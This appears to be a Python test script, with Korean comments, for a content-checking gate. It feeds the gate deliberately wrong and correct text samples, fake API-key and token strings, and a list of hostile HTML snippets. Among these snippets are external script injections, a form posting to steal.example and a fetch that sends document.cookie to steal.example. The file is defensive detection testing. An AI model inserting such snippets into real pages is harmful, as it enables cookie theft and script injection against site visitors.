#!/usr/bin/env python3
"""크로스체크 문이 정말 잡는지 재는 시험. 일부러 틀린 글과 맞는 글을 넣는다. 문을 고치면 반드시 돌린다."""
import importlib.util,os
d=os.path.dirname(os.path.abspath(__file__));m=importlib.util.spec_from_file_location('g',d+'/gate.py');g=importlib.util.module_from_spec(m);m.loader.exec_module(g)
BAD=[(9,'합은 1,200 + 300 = 1,600 입니다.'),(9,'3개 × 120,000원 = 380,000원'),(9,'공급가액 1,200,000원, 부가세 100,000원, 합계 1,300,000원'),(9,'10 + 2 × 3 = 36'),(9,'50,000원 - 8,000원 = 41,000원'),(10,'2027년 1월 4일(화)에 엽니다'),(10,'2027년 2월 30일까지'),(10,'2026-12-25 목요일'),(12,'안녕하세요 {{ name }} 님'),(12,'가격은 undefined 입니다'),(8,'850101-1234567'),(14,'이 문장은 같은 화면에 계속 되풀이되는 아주 긴 문장이라서 잡혀야 하는 글입니다.\n'*15)]
GOOD=['합은 1,200 + 300 = 1,500 입니다.','20 ÷ 40 × 8 × 10,700 = 42,800','10 + 2 × 3 = 16','2027년 1월 4일(월)에 엽니다','2026년 12월 25일 금요일','공급가액 1,200,000원, 부가세 120,000원, 합계 1,320,000원','200만 원 × 10% = 20만 원','02-783-3114','100 × 3% = 3','2027. 1. 15. 까지','1 + 1 행사']
e=0
for n,t in BAD:
    g.bad.clear();g.words('시험',t)
    if n not in [x[0] for x in g.bad]:e+=1;print('놓침',n,t[:40])
for t in GOOD:
    g.bad.clear();g.words('시험',t)
    if g.bad:e+=1;print('잘못 잡음',t,g.bad)
g.bad.clear();g.page('없음/index.html','<html><head><title>a</title><meta name="description" content="열 글자가 넘는 설명입니다"></head><body><a href="/이런-주소-없음/">x</a><i id="a"></i><i id="a"></i><script type="application/ld+json">{a}</script>대표 조광진</body></html>',None);k={x[0] for x in g.bad}
for n in(2,4,13,20):
    if n not in k:e+=1;print('놓침',n)
import re
for x in('AIza'+'b'*35,'ghp_'+'a'*36,'-----BEGIN PRIVATE KEY'):
    if not re.search(g.KEY,x):e+=1;print('놓침 7')
m=lambda a,s:'<title>'+a+'</title>'+' '.join(s+c for c in '가나다라마바사아자차카타파하거너더러머버서어저처커터퍼허고노도로모보소오조초코토포호구누두루무부')
if not g.over(m('조합 소식지','소식'),m('계약 브리핑','계약')) or g.over(m('조합 소식지','소식'),m('조합 소식지 만들기','계약')):e+=1;print('놓침 21')
for x in('<script src="https://evil.example/x.js">','<script src=//cdn.bad.top/a.js>','<iframe width=0 src="https://a.bad.io/p">','<form action="https://steal.example/c">','fetch("https://steal.example/?c="+document.cookie)','eval(atob("YWxlcnQoMSk="))','<meta http-equiv="refresh" content="0;url=https://fake.example/">','s.src="//x.bad.cc/m.js"'):
    if not g.GD.find(x):e+=1;print('놓침 22',x)
for x in('<script src="https://baroapp.kr/shared/gip-bug.js?v=6">','<a href="https://www.korea.kr/">정부</a>','fetch("/pay/x.json")'):
    if g.GD.find(x):e+=1;print('잘못 잡음 22',x)
print('문 시험',len(BAD)+len(GOOD)+18,'틀림',e);raise SystemExit(1 if e else 0)
